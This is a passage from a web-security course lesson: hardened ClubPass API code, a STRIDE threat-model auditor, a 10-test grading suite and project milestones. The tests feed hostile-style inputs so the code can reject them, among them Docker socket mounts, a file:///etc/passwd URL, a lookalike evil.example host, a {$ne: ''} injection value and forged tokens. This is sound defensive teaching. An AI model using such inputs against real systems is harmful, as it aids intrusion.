    ...existingUser,
    oauthProvider: oauthProfile.provider,
    oauthSub: oauthProfile.sub,
    emailVerified: true,
    <span class="tok-comment">// Security rule (real student bug 15/11/2026): wipe untrusted password on unverified merge</span>
    passwordHash: wasVerified ? existingUser.passwordHash : null,
  };
}

<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// PART 3 (Lesson 0.2): Automated STRIDE Threat Model Auditor</span>
<span class="tok-comment">// =========================================================================</span>
const STRIDE_RULES = [
  { code: 'S', threat: 'Spoofing', required: 'signed_session', applies: () =&gt; true },
  { code: 'T', threat: 'Tampering', required: 'input_allowlist', applies: (r) =&gt; r.acceptsBody === true },
  { code: 'R', threat: 'Repudiation', required: 'audit_log', applies: (r) =&gt; r.sensitiveAction === true },
  { code: 'I', threat: 'Information Disclosure', required: 'owner_check', applies: (r) =&gt; r.returnsPrivateData === true },
  { code: 'D', threat: 'Denial of Service', required: 'rate_limit', applies: () =&gt; true },
  { code: 'E', threat: 'Elevation of Privilege', required: 'server_role_check', applies: (r) =&gt; r.adminOnly === true },
];

export function evaluateThreatModelSafe(model) {
  const findings = [];
  for (const routeEntry of model?.routes ?? []) {
    const controls = new Set(routeEntry.controls ?? []);
    for (const rule of STRIDE_RULES) {
      if (rule.applies(routeEntry) &amp;&amp; !controls.has(rule.required)) {
        findings.push({
          route: routeEntry.route,
          strideCode: rule.code,
          threat: rule.threat,
          missingControl: rule.required,
        });
      }
    }
  }
  return findings;
}

<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// PART 4 (Lessons 0.8 &amp; 0.2): Hardened ClubPass HTTP Handler</span>
<span class="tok-comment">// =========================================================================</span>
const GATE_RE = /^[A-Z][0-9]{1,2}$/;

export function signClubPassToken(secret, userId, role) {
  const payload = &#96;&#36;{userId}.&#36;{role}&#96;;
  const sig = crypto.createHmac('sha256', secret).update(payload).digest('hex');
  return &#96;&#36;{payload}.&#36;{sig}&#96;;
}

function verifyClubPassToken(secret, authHeader) {
  if (typeof authHeader !== 'string' || !authHeader.startsWith('Bearer ')) {
    return null;
  }
  const token = authHeader.slice('Bearer '.length);
  const parts = token.split('.');
  if (parts.length !== 3) return null;
  const [userId, role, providedSig] = parts;
  if (!userId || (role !== 'student' &amp;&amp; role !== 'staff') || !providedSig) {
    return null;
  }
  const expectedSig = crypto
    .createHmac('sha256', secret)
    .update(&#96;&#36;{userId}.&#36;{role}&#96;)
    .digest('hex');
  const a = Buffer.from(providedSig, 'utf8');
  const b = Buffer.from(expectedSig, 'utf8');
  if (a.length !== b.length || !crypto.timingSafeEqual(a, b)) {
    return null;
  }
  return { userId, role };
}

export function createClubPassAppSafe({ secret, maxRequestsPerActor = 5 }) {
  const passes = new Map([
    ['P-101', { id: 'P-101', ownerId: 'sv-an', event: 'AI Hackathon', status: 'ISSUED', secretQr: 'QR-AN-8821' }],
    ['P-102', { id: 'P-102', ownerId: 'sv-binh', event: 'Cyber CTF', status: 'ISSUED', secretQr: 'QR-BINH-4409' }],
  ]);
  const auditLogs = [];
  const requestCounts = new Map();

  async function handleRequest(request) {
    <span class="tok-comment">// [S] Spoofing defence: verify HMAC-signed Bearer token (ignore x-user-id / x-user-role)</span>
    const actor = verifyClubPassToken(secret, request.headers.get('authorization'));
    if (!actor) {
      return Response.json({ error: 'UNAUTHORIZED' }, { status: 401 });
    }

    <span class="tok-comment">// [D] Authenticated-layer rate limit by verified actor.userId (immune to x-client-ip spoofing;</span>
    <span class="tok-comment">//     production also needs a pre-auth IP/edge rate limit via a trusted reverse proxy)</span>
    const nextCount = (requestCounts.get(actor.userId) ?? 0) + 1;
    requestCounts.set(actor.userId, nextCount);
    if (nextCount &gt; maxRequestsPerActor) {
      return Response.json({ error: 'RATE_LIMIT_EXCEEDED' }, { status: 429 });
    }

    const url = new URL(request.url);
    const passMatch = url.pathname.match(/^&#92;/api&#92;/passes&#92;/([A-Z0-9-]+)$/);
    if (request.method === 'GET' &amp;&amp; passMatch) {
      const pass = passes.get(passMatch[1]);
      if (!pass) return Response.json({ error: 'NOT_FOUND' }, { status: 404 });
      <span class="tok-comment">// [I] Information Disclosure / IDOR defence: owner or staff only</span>
      if (pass.ownerId !== actor.userId &amp;&amp; actor.role !== 'staff') {
        return Response.json({ error: 'FORBIDDEN_NOT_OWNER' }, { status: 403 });
      }
      return Response.json({ pass }, { status: 200 });
    }

    const checkinMatch = url.pathname.match(/^&#92;/api&#92;/passes&#92;/([A-Z0-9-]+)&#92;/checkin$/);
    if (request.method === 'POST' &amp;&amp; checkinMatch) {
      <span class="tok-comment">// [E] Elevation of Privilege defence: verified server-side staff role required</span>
      if (actor.role !== 'staff') {
        return Response.json({ error: 'FORBIDDEN_STAFF_ONLY' }, { status: 403 });
      }
      const pass = passes.get(checkinMatch[1]);
      if (!pass) return Response.json({ error: 'NOT_FOUND' }, { status: 404 });

      let body;
      try {
        body = await request.json();
      } catch {
        return Response.json({ error: 'INVALID_JSON' }, { status: 400 });
      }
      if (!body || typeof body !== 'object' || Array.isArray(body)) {
        return Response.json({ error: 'INVALID_BODY' }, { status: 400 });
      }

      <span class="tok-comment">// [T] Tampering / Mass Assignment defence: allowlist ONLY { gate }</span>
      const keys = Object.keys(body);
      const unknownKeys = keys.filter((k) =&gt; k !== 'gate');
      if (unknownKeys.length &gt; 0) {
        return Response.json({ error: &#96;UNKNOWN_FIELDS:&#36;{unknownKeys.join(',')}&#96; }, { status: 400 });
      }
      if (typeof body.gate !== 'string' || !GATE_RE.test(body.gate)) {
        return Response.json({ error: 'INVALID_GATE_FORMAT' }, { status: 400 });
      }

      const updated = { ...pass, status: 'CHECKED_IN', gate: body.gate, checkedInBy: actor.userId };
      passes.set(pass.id, updated);

      <span class="tok-comment">// [R] Repudiation defence: structured immutable audit log</span>
      auditLogs.push({
        actorId: actor.userId,
        action: 'CHECKIN_PASS',
        targetId: pass.id,
        gate: body.gate,
        at: new Date().toISOString(),
      });
      return Response.json({ pass: updated }, { status: 200 });
    }

    return Response.json({ error: 'ROUTE_NOT_FOUND' }, { status: 404 });
  }

  return {
    handleRequest,
    getAuditLogs: () =&gt; auditLogs.map((entry) =&gt; ({ ...entry })),
  };
}

<span class="tok-comment">// --- Self-run verification when executed directly ---</span>
if (process.argv[1] &amp;&amp; import.meta.url === pathToFileURL(process.argv[1]).href) {
  console.log('=== [1] HARDENED DOCKER AUDIT &amp; URL SCOPE GUARD ===');
  const safeDocker = auditDockerLabSpecSafe({
    projectDir: '/workspace/clubpass-lab',
    ports: ['127.0.0.1:3000:3000'],
    volumes: ['./seed-data:/app/seed:ro', 'clubpass_data:/data'],
    privileged: false,
    capDrop: ['ALL'],
    noNewPrivileges: true,
    memoryLimit: '512m',
    pidsLimit: 256,
  });
  console.log('Hardened Docker spec safe?:', safeDocker.safe);
  try {
    assertSafeLabTargetSafe('http://127.0.0.1.evil.example/api');
  } catch (err) {
    console.log('Blocked spoofed host:', err.message);
  }
  console.log('Allowed local target:', assertSafeLabTargetSafe('http://127.0.0.1:18503/api/passes/P-101').origin);

  console.log('&#92;n=== [2] SAFE PUBLIC CONFIG, CONSTANT-TIME COMPARE &amp; OAUTH MERGE ===');
  const pubCfg = buildPublicConfigSafe({
    APP_NAME: 'ClubPass Campus',
    CAMPUS_CODE: 'FPTU-HCM',
    SUPPORT_EMAIL: 'clubpass@example.edu',
    PAYMENT_API_SECRET: 'sk_live_clubpass_99281a',
  });
  console.log('Safe public keys:', Object.keys(pubCfg).join(', '));
  console.log('Constant-time webhook verify (wrong len):', verifyInternalWebhookSafe('short', 'sync_tok_fptu_77412b'));
  const mergedUnverified = mergeOAuthAccountSafe(
    { email: 'linh@fpt.edu.vn', emailVerified: false, passwordHash: 'scrypt$attacker_hash' },
    { provider: 'google', sub: 'g-9001', email: 'linh@fpt.edu.vn', emailVerified: true }
  );
  console.log('Unverified merge cleared attacker passwordHash?:', mergedUnverified.passwordHash === null);
  try {
    mergeOAuthAccountSafe(
      { email: 'linh@fpt.edu.vn', emailVerified: false, passwordHash: 'scrypt$attacker_hash' },
      { provider: 'untrusted-idp', sub: 'u-9', email: 'linh@fpt.edu.vn', emailVerified: false }
    );
  } catch (err) {
    console.log('Blocked unverified IdP merge:', err.message);
  }

  console.log('&#92;n=== [3] AUTOMATED STRIDE THREAT MODEL AUDIT ===');
  const before = evaluateThreatModelSafe({
    routes: [
      { route: 'GET /api/passes/:id', acceptsBody: false, sensitiveAction: false, returnsPrivateData: true, adminOnly: false, controls: [] },
      { route: 'POST /api/passes/:id/checkin', acceptsBody: true, sensitiveAction: true, returnsPrivateData: false, adminOnly: true, controls: [] },
    ],
  });
  console.log('STRIDE findings BEFORE hardening:', before.length);

  console.log('&#92;n=== [4] HARDENED CLUBPASS API RUNTIME CHECK ===');
  const DEMO_SECRET = 'demo-only-local-lab0-secret-never-hardcode-in-prod';
  const app = createClubPassAppSafe({ secret: DEMO_SECRET, maxRequestsPerActor: 3 });
  const studentTok = signClubPassToken(DEMO_SECRET, 'sv-an', 'student');
  const staffTok = signClubPassToken(DEMO_SECRET, 'staff-hoa', 'staff');

  const rSpoof = await app.handleRequest(
    new Request('http://127.0.0.1:18503/api/passes/P-102', { headers: { 'x-user-id': 'sv-binh' } })
  );
  const rIdor = await app.handleRequest(
    new Request('http://127.0.0.1:18503/api/passes/P-102', { headers: { authorization: &#96;Bearer &#36;{studentTok}&#96; } })
  );
  const rCheckinOk = await app.handleRequest(
    new Request('http://127.0.0.1:18503/api/passes/P-101/checkin', {
      method: 'POST',
      headers: { 'content-type': 'application/json', authorization: &#96;Bearer &#36;{staffTok}&#96; },
      body: JSON.stringify({ gate: 'A1' }),
    })
  );
  console.log('Header spoofing status:', rSpoof.status, '| IDOR status:', rIdor.status, '| Staff checkin status:', rCheckinOk.status, '| Audit log entries:', app.getAuditLogs().length);
}</code></pre>

<div class="out">=== [1] HARDENED DOCKER AUDIT &amp; URL SCOPE GUARD ===
Hardened Docker spec safe?: true
Blocked spoofed host: OUT_OF_SCOPE_HOST
Allowed local target: http://127.0.0.1:18503

=== [2] SAFE PUBLIC CONFIG, CONSTANT-TIME COMPARE &amp; OAUTH MERGE ===
Safe public keys: appName, campusCode, supportEmail
Constant-time webhook verify (wrong len): false
Unverified merge cleared attacker passwordHash?: true
Blocked unverified IdP merge: OAUTH_EMAIL_NOT_VERIFIED

=== [3] AUTOMATED STRIDE THREAT MODEL AUDIT ===
STRIDE findings BEFORE hardening: 8

=== [4] HARDENED CLUBPASS API RUNTIME CHECK ===
Header spoofing status: 401 | IDOR status: 403 | Staff checkin status: 200 | Audit log entries: 1</div>

<div class="callout warn"><strong>Lab-scope limitations (read before copying patterns to production):</strong>
  <ul>
    <li><strong>Minimal HMAC token format:</strong> <code>signClubPassToken</code> / <code>verifyClubPassToken</code> has <strong>no expiration (<code>exp</code>)</strong>, is not a standard format such as JWT (base64url JSON + registered claims) or opaque server-side sessions, and splits on <code>'.'</code> — so any <code>userId</code> containing a dot breaks parsing.</li>
    <li><strong>Non-resetting counter:</strong> <code>requestCounts</code> is an in-memory map with <strong>no sliding or fixed time window</strong>, so counts never reset until the process restarts.</li>
    <li><strong>Rate limit sits after auth:</strong> because <code>createClubPassAppSafe</code> verifies the Bearer token before incrementing <code>requestCounts</code>, requests without a valid token only receive <code>401</code> and are never rate-limited — meaning anonymous floods or token-guessing bursts are not throttled here. In production, add a <strong>pre-auth IP rate-limit layer</strong> (reading client IPs only from a trusted reverse proxy / edge gateway) ahead of this authenticated per-actor limit.</li>
    <li><strong>Where these get upgraded:</strong> <strong>Challenge 1</strong> below adds immediate revocation (<code>roleVersion</code>), and <strong>Chapter 4</strong> (<a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">Lesson 4.2 — Sessions &amp; cookies</a>, <a href="/courses/web-security/learn?lessonSlug=sec-4-3-jwt">Lesson 4.3 — JWT pitfalls</a>, and <a href="/courses/web-security/learn?lessonSlug=sec-4-4-brute-force">Lesson 4.4 — Brute force &amp; rate limiting</a>) covers <code>exp</code>, standard token/session formats, and windowed/layered rate limits in full.</li>
  </ul>
</div>

<p>Now run the automated 10-point grading suite (<code>chay/sec-0-3-lab/03-bo-test-cham-diem.mjs</code>) using <code>node --test --test-reporter=spec chay/sec-0-3-lab/03-bo-test-cham-diem.mjs</code>. To grade your own solution, change line 15 from <code>'./02-loi-giai-clubpass.mjs'</code> to <code>'./my-fix.mjs'</code>.</p>

<pre><code class="language-javascript"><span class="tok-comment">// Save as 03-bo-test-cham-diem.mjs</span>
<span class="tok-comment">// Run: node --test --test-reporter=spec chay/sec-0-3-lab/03-bo-test-cham-diem.mjs</span>
<span class="tok-comment">// Automated 10-point grading suite for Lab 0 (Chapter 0 — Safe Lab, Real Blunders &amp; Threat Modelling).</span>
import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import {
  auditDockerLabSpecSafe,
  assertSafeLabTargetSafe,
  buildPublicConfigSafe,
  verifyInternalWebhookSafe,
  mergeOAuthAccountSafe,
  evaluateThreatModelSafe,
  createClubPassAppSafe,
  signClubPassToken,
} from './02-loi-giai-clubpass.mjs';

const TEST_SECRET = 'lab0-test-only-hmac-secret-2026';

describe('Lab 0 — Chapter 0 Security Foundations &amp; Threat Modelling (10/10 Rubric)', () =&gt; {
  it('1. Audits Docker lab specs: catches all 6 isolation mistakes (incl. mount allowlist) and passes hardened config', () =&gt; {
    const unsafe = auditDockerLabSpecSafe({
      projectDir: '/workspace/clubpass-lab',
      ports: ['3000:3000'],
      volumes: [
        '/var/run/docker.sock:/var/run/docker.sock',
        '/proc:/host-proc',
        '../outside-secrets:/secrets',
        '/workspace/clubpass-lab-evil:/evil',
      ],
      privileged: true,
      capDrop: [],
      noNewPrivileges: false,
      memoryLimit: null,
      pidsLimit: null,
    });
    assert.equal(unsafe.safe, false);
    const mountFindings = unsafe.findings.filter((f) =&gt; f.rule === 'NO_DANGEROUS_MOUNTS');
    assert.equal(mountFindings.length, 4);
    const rules = new Set(unsafe.findings.map((f) =&gt; f.rule));
    for (const expected of [
      'LOOPBACK_ONLY',
      'NO_DANGEROUS_MOUNTS',
      'NO_PRIVILEGED',
      'DROP_CAPABILITIES',
      'NO_NEW_PRIVILEGES',
      'RESOURCE_LIMITS',
    ]) {
      assert.ok(rules.has(expected), &#96;Missing rule &#36;{expected}&#96;);
    }

    const hardened = auditDockerLabSpecSafe({
      projectDir: '/workspace/clubpass-lab',
      ports: ['127.0.0.1:3000:3000'],
      volumes: ['./seed-data:/app/seed:ro', 'clubpass_data:/data'],
      privileged: false,
      capDrop: ['ALL'],
      noNewPrivileges: true,
      memoryLimit: '512m',
      pidsLimit: 256,
    });
    assert.equal(hardened.safe, true);
    assert.equal(hardened.findings.length, 0);
  });

  it('2. Scope guard parses with new URL(): blocks lookalike hosts, non-HTTP, and disallowed ports', () =&gt; {
    assert.throws(() =&gt; assertSafeLabTargetSafe('http://127.0.0.1.evil.example/api'), /OUT_OF_SCOPE_HOST/);
    assert.throws(() =&gt; assertSafeLabTargetSafe('https://example.com/login'), /OUT_OF_SCOPE_HOST/);
    assert.throws(() =&gt; assertSafeLabTargetSafe('file:///etc/passwd'), /DISALLOWED_PROTOCOL/);
    assert.throws(() =&gt; assertSafeLabTargetSafe('http://127.0.0.1:22/'), /DISALLOWED_LAB_PORT/);

    const ok1 = assertSafeLabTargetSafe('http://127.0.0.1:3000/rest/products/search');
    const ok2 = assertSafeLabTargetSafe('http://localhost:18503/api/passes');
    const ok3 = assertSafeLabTargetSafe('http://[::1]:8080/WebGoat');
    assert.equal(ok1.port, 3000);
    assert.equal(ok2.port, 18503);
    assert.equal(ok3.hostname, '[::1]');
  });

  it('3. Public config uses strict allowlist and never ships server secrets to the browser', () =&gt; {
    const pub = buildPublicConfigSafe({
      APP_NAME: 'ClubPass Campus',
      CAMPUS_CODE: 'FPTU-HCM',
      SUPPORT_EMAIL: 'clubpass@example.edu',
      PAYMENT_API_SECRET: 'sk_live_secret_123',
      INTERNAL_SYNC_TOKEN: 'sync_tok_999',
      NEW_FUTURE_SECRET: 'must_not_leak',
    });
    assert.deepEqual(Object.keys(pub).sort(), ['appName', 'campusCode', 'supportEmail']);
    assert.equal(pub.PAYMENT_API_SECRET, undefined);
    assert.equal(pub.NEW_FUTURE_SECRET, undefined);
  });

  it('4. Constant-time webhook verification handles wrong values, wrong lengths, and non-strings safely', () =&gt; {
    assert.equal(verifyInternalWebhookSafe('sync_tok_fptu_77412b', 'sync_tok_fptu_77412b'), true);
    assert.equal(verifyInternalWebhookSafe('sync_tok_fptu_77412x', 'sync_tok_fptu_77412b'), false);
    assert.equal(verifyInternalWebhookSafe('short', 'sync_tok_fptu_77412b'), false);
    assert.equal(verifyInternalWebhookSafe(null, 'sync_tok_fptu_77412b'), false);
    assert.equal(verifyInternalWebhookSafe({ $ne: '' }, 'sync_tok_fptu_77412b'), false);
  });

  it('5. OAuth merge requires verified matching IdP email and wipes untrusted password on unverified account', () =&gt; {
    const unverified = mergeOAuthAccountSafe(
      { email: 'linh@fpt.edu.vn', emailVerified: false, passwordHash: 'scrypt$attacker' },
      { provider: 'google', sub: 'g-1', email: ' LINH@fpt.edu.vn ', emailVerified: true }
    );
    assert.equal(unverified.emailVerified, true);
    assert.equal(unverified.passwordHash, null);

    const verified = mergeOAuthAccountSafe(
      { email: 'nam@fpt.edu.vn', emailVerified: true, passwordHash: 'scrypt$legit_owner' },
      { provider: 'google', sub: 'g-2', email: 'nam@fpt.edu.vn', emailVerified: true }
    );
    assert.equal(verified.emailVerified, true);
    assert.equal(verified.passwordHash, 'scrypt$legit_owner');

    assert.throws(
      () =&gt;
        mergeOAuthAccountSafe(
          { email: 'linh@fpt.edu.vn', emailVerified: false, passwordHash: 'scrypt$attacker' },
          { provider: 'untrusted-idp', sub: 'u-1', email: 'linh@fpt.edu.vn', emailVerified: false }
        ),
      /OAUTH_EMAIL_NOT_VERIFIED/
    );

    assert.throws(
      () =&gt;
        mergeOAuthAccountSafe(
          { email: 'linh@fpt.edu.vn', emailVerified: false, passwordHash: 'scrypt$attacker' },
          { provider: 'google', sub: 'g-3', email: 'other@fpt.edu.vn', emailVerified: true }
        ),
      /OAUTH_EMAIL_MISMATCH/
    );
  });

  it('6. STRIDE threat model engine catches all 6 missing control categories on unhardened routes', () =&gt; {
    const findings = evaluateThreatModelSafe({
      routes: [
        { route: 'GET /api/passes/:id', acceptsBody: false, sensitiveAction: false, returnsPrivateData: true, adminOnly: false, controls: [] },
        { route: 'POST /api/passes/:id/checkin', acceptsBody: true, sensitiveAction: true, returnsPrivateData: false, adminOnly: true, controls: [] },
      ],
    });
    assert.equal(findings.length, 8);
    const codes = new Set(findings.map((f) =&gt; f.strideCode));
    assert.deepEqual([...codes].sort(), ['D', 'E', 'I', 'R', 'S', 'T']);
  });

  it('7. STRIDE threat model engine reports 0 findings once all baseline controls are present', () =&gt; {
    const findings = evaluateThreatModelSafe({
      routes: [
        {
          route: 'GET /api/passes/:id',
          acceptsBody: false,
          sensitiveAction: false,
          returnsPrivateData: true,
          adminOnly: false,
          controls: ['signed_session', 'owner_check', 'rate_limit'],
        },
        {
          route: 'POST /api/passes/:id/checkin',
          acceptsBody: true,
          sensitiveAction: true,
          returnsPrivateData: false,
          adminOnly: true,
          controls: ['signed_session', 'input_allowlist', 'audit_log', 'rate_limit', 'server_role_check'],
        },
      ],
    });
    assert.equal(findings.length, 0);
  });

  it('8. [S] &amp; [I] Blocks spoofed headers/forged tokens (401) and IDOR reads (403) while allowing owner', async () =&gt; {
    const app = createClubPassAppSafe({ secret: TEST_SECRET, maxRequestsPerActor: 10 });
    const anTok = signClubPassToken(TEST_SECRET, 'sv-an', 'student');

    const spoofHeader = await app.handleRequest(
      new Request('http://127.0.0.1:18503/api/passes/P-102', {
        headers: { 'x-user-id': 'sv-binh', 'x-user-role': 'staff' },
      })
    );
    assert.equal(spoofHeader.status, 401);

    const forgedToken = await app.handleRequest(
      new Request('http://127.0.0.1:18503/api/passes/P-102', {
        headers: { authorization: 'Bearer sv-binh.staff.deadbeef' },
      })
    );
    assert.equal(forgedToken.status, 401);

    const idorRead = await app.handleRequest(
      new Request('http://127.0.0.1:18503/api/passes/P-102', {
        headers: { authorization: &#96;Bearer &#36;{anTok}&#96; },
      })
    );
    assert.equal(idorRead.status, 403);

    const ownRead = await app.handleRequest(
      new Request('http://127.0.0.1:18503/api/passes/P-101', {
        headers: { authorization: &#96;Bearer &#36;{anTok}&#96; },
      })
    );
    assert.equal(ownRead.status, 200);
    const body = await ownRead.json();
    assert.equal(body.pass.secretQr, 'QR-AN-8821');
  });

  it('9. [E], [T], [R] Blocks student checkin (403) &amp; extra fields (400), logs valid staff checkin', async () =&gt; {
    const app = createClubPassAppSafe({ secret: TEST_SECRET, maxRequestsPerActor: 10 });
    const anTok = signClubPassToken(TEST_SECRET, 'sv-an', 'student');
    const staffTok = signClubPassToken(TEST_SECRET, 'staff-hoa', 'staff');

    const studentCheckin = await app.handleRequest(
      new Request('http://127.0.0.1:18503/api/passes/P-101/checkin', {
        method: 'POST',
        headers: { 'content-type': 'application/json', authorization: &#96;Bearer &#36;{anTok}&#96; },
        body: JSON.stringify({ gate: 'A1' }),
      })
    );
    assert.equal(studentCheckin.status, 403);

    const massAssign = await app.handleRequest(
      new Request('http://127.0.0.1:18503/api/passes/P-101/checkin', {
        method: 'POST',
        headers: { 'content-type': 'application/json', authorization: &#96;Bearer &#36;{staffTok}&#96; },
        body: JSON.stringify({ gate: 'A1', role: 'superadmin' }),
      })
    );
    assert.equal(massAssign.status, 400);

    const validCheckin = await app.handleRequest(
      new Request('http://127.0.0.1:18503/api/passes/P-101/checkin', {
        method: 'POST',
        headers: { 'content-type': 'application/json', authorization: &#96;Bearer &#36;{staffTok}&#96; },
        body: JSON.stringify({ gate: 'A1' }),
      })
    );
    assert.equal(validCheckin.status, 200);
    const logs = app.getAuditLogs();
    assert.equal(logs.length, 1);
    assert.equal(logs[0].actorId, 'staff-hoa');
    assert.equal(logs[0].action, 'CHECKIN_PASS');
    assert.equal(logs[0].targetId, 'P-101');
  });

  it('10. [D] Per-actor rate limit triggers 429 even when caller spoofs a new x-client-ip each call', async () =&gt; {
    const app = createClubPassAppSafe({ secret: TEST_SECRET, maxRequestsPerActor: 3 });
    const anTok = signClubPassToken(TEST_SECRET, 'sv-an', 'student');

    const statuses = [];
    for (let i = 1; i &lt;= 4; i++) {
      const res = await app.handleRequest(
        new Request('http://127.0.0.1:18503/api/passes/P-101', {
          headers: {
            authorization: &#96;Bearer &#36;{anTok}&#96;,
            'x-client-ip': &#96;203.0.113.&#36;{i}&#96;,
          },
        })
      );
      statuses.push(res.status);
    }
    assert.deepEqual(statuses, [200, 200, 200, 429]);
  });
});</code></pre>

<div class="out">▶ Lab 0 — Chapter 0 Security Foundations &amp; Threat Modelling (10/10 Rubric)
  ✔ 1. Audits Docker lab specs: catches all 6 isolation mistakes (incl. mount allowlist) and passes hardened config (1.119459ms)
  ✔ 2. Scope guard parses with new URL(): blocks lookalike hosts, non-HTTP, and disallowed ports (0.3395ms)
  ✔ 3. Public config uses strict allowlist and never ships server secrets to the browser (0.386959ms)
  ✔ 4. Constant-time webhook verification handles wrong values, wrong lengths, and non-strings safely (0.089375ms)
  ✔ 5. OAuth merge requires verified matching IdP email and wipes untrusted password on unverified account (0.132625ms)
  ✔ 6. STRIDE threat model engine catches all 6 missing control categories on unhardened routes (0.126875ms)
  ✔ 7. STRIDE threat model engine reports 0 findings once all baseline controls are present (0.072ms)
  ✔ 8. [S] &amp; [I] Blocks spoofed headers/forged tokens (401) and IDOR reads (403) while allowing owner (12.32675ms)
  ✔ 9. [E], [T], [R] Blocks student checkin (403) &amp; extra fields (400), logs valid staff checkin (1.588958ms)
  ✔ 10. [D] Per-actor rate limit triggers 429 even when caller spoofs a new x-client-ip each call (0.559083ms)
✔ Lab 0 — Chapter 0 Security Foundations &amp; Threat Modelling (10/10 Rubric) (17.549417ms)
ℹ tests 10
ℹ suites 1
ℹ pass 10
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 81.491625</div>

<h3>🚀 Stretch challenges (for learners who want to push further)</h3>
<ul>
  <li><strong>Challenge 1 — Add session revocation (<code>roleVersion</code>) to ClubPass:</strong> mirror the real student production fix from 15/11/2026 (<a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Start here 1/2</a>): include a numeric <code>roleVersion</code> inside <code>signClubPassToken</code>, store each user's current version in a <code>Map</code>, reject older tokens with <code>401 SESSION_REVOKED</code> after a password reset or role demotion, and write Test #11 proving old tokens die immediately.</li>
  <li><strong>Challenge 2 — Support IPv6 loopback <code>[::1]</code>, Compose long syntax, <code>network_mode: host</code>, and real <code>docker-compose.yml</code> parsing:</strong> notice that our basic <code>split(':')</code> check in <code>auditDockerLabSpecSafe</code> already rejects <code>0.0.0.0:3000:3000</code> and <code>[::]:3000:3000</code>, but it <em>falsely flags</em> valid IPv6 loopback <code>[::1]:3000:3000</code> because the colons inside <code>[::1]</code> break naive splitting. Upgrade <code>auditDockerLabSpecSafe</code> so it: (a) properly parses bracketed IPv6 and allows <code>[::1]:3000:3000</code> while still rejecting hostless ports (<code>"3000"</code>, <code>"3000:3000"</code>) and wildcards (<code>0.0.0.0</code>, <code>[::]</code>); (b) audits Compose <strong>long syntax</strong> port objects (<code>{ target: 3000, published: 3000, host_ip: '127.0.0.1' }</code>, flagging missing or non-loopback <code>host_ip</code>) and rejects <code>network_mode: 'host'</code>; and (c) reads a real <code>docker-compose.yml</code> file to warn before <code>docker compose up</code> runs.</li>
  <li><strong>Challenge 3 — Switch IDOR to anti-enumeration <code>404</code> mode:</strong> add an optional <code>hideUnauthorizedAs404: true</code> flag to <code>createClubPassAppSafe</code> so unauthorized reads on <code>GET /api/passes/:id</code> return the exact same <code>404 NOT_FOUND</code> body as nonexistent IDs, preventing pass-ID enumeration.</li>
</ul>

<h3>🛠 Project Milestone 0 — Official Topic Registration, Safe Lab &amp; 20-Minute Threat Model</h3>
<p>This is where your <strong>course-long security project</strong> officially begins! In <a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Start here (1/2)</a>, you previewed six suggested topics (plus a custom option). In <strong>Milestone 0</strong>, you lock in your topic, initialize your repository safely, set up a loopback-only local Docker lab, and write your first 20-minute STRIDE threat model — creating the foundation that Chapters 1 through 11 will harden milestone by milestone.</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Layer 1 · Repo &amp; Topic Lock</span><span class="lz-v">Initialize Git repo with <code>.gitignore</code> blocking <code>.env*</code>, <code>*.pem</code>, and <code>*.key</code>; document your chosen topic, at least 2 user roles, 1 database, and 1 sensitive data flow in <code>README.md</code>.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 2 · Safe Local Lab</span><span class="lz-v">Add a loopback-only <code>docker-compose.lab.yml</code> (all ports bound to <code>127.0.0.1</code>, <code>cap_drop: [ALL]</code>, <code>no-new-privileges:true</code>, memory/PID limits, synthetic seed data only) — see <a href="/courses/docker">Docker course</a> for deeper Compose options.</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 3 · 20-Min STRIDE Doc</span><span class="lz-v">Write <code>docs/milestone-0-threat-model.md</code> answering Adam Shostack's 4 questions: ≥ 4 Assets, ≥ 3 Threat Actors, Trust Boundaries / Attack Surface route table, and a 6-row STRIDE table with META mitigations (<a href="/courses/threat-modeling">Threat Modeling course</a> for reading further).</span></div>
  <div class="lz-layer"><span class="lz-k">Layer 4 · Baseline Security Test</span><span class="lz-v">Commit at least 2 automated smoke tests (<code>node --test</code>, Vitest, or JUnit — <a href="/courses/testing">Testing course</a>) checking that your public config never exposes secrets and your local test script rejects out-of-scope URLs.</span></div>
</div>

<h4>What Milestone 0 means for each suggested course topic</h4>
<table>
  <thead>
    <tr><th>#</th><th>Course project topic</th><th>Top Assets &amp; first STRIDE focus for <code>docs/milestone-0-threat-model.md</code></th></tr>
  </thead>
  <tbody>
    <tr><td>1</td><td><strong>LabFlow — Campus Lab &amp; Equipment Booking API</strong></td><td>Assets: booking records, lecturer approval state, session secret, lab equipment inventory. Top threats: student spoofing lecturer role (<code>[S][E]</code>), reading another student's booking (<code>[I]</code>), mass-assigning <code>status: APPROVED</code> (<code>[T]</code>).</td></tr>
    <tr><td>2</td><td><strong>MiniLMS — Course Store &amp; Homework Submission Portal</strong></td><td>Assets: paid lesson access, student submissions, grading integrity, payment webhook secret. Top threats: reading paid lessons without enrolling (<code>[I]</code>), forging payment webhook (<code>[S][T]</code>), spamming homework uploads (<code>[D]</code>).</td></tr>
    <tr><td>3</td><td><strong>CampusWallet — Internal Points &amp; Canteen Payment Sandbox</strong></td><td>Assets: student balances, transfer ledger, webhook signing key, admin adjustment log. Top threats: negative-amount transfers or tampering price (<code>[T]</code>), replaying/denying transfers (<code>[R]</code>), unauthorized balance reads (<code>[I]</code>).</td></tr>
    <tr><td>4</td><td><strong>StudyHub — Student Q&amp;A &amp; Markdown Notes Network</strong></td><td>Assets: user accounts/sessions, private drafts, blocked-user privacy rules, moderator privileges. Top threats: stealing session cookies via notes (<code>[T][I]</code>), leaking activity to blocked users (<code>[I]</code>), credential stuffing (<code>[S][D]</code>).</td></tr>
    <tr><td>5</td><td><strong>ClinicDesk — Small Clinic Appointment &amp; Patient Records Portal</strong></td><td>Assets: patient medical notes, doctor schedule integrity, staff accounts, audit logs. Top threats: IDOR across patient IDs (<code>[I]</code>), unlogged edits to prescriptions/records (<code>[R]</code>), stale sessions after password change (<code>[S]</code>).</td></tr>
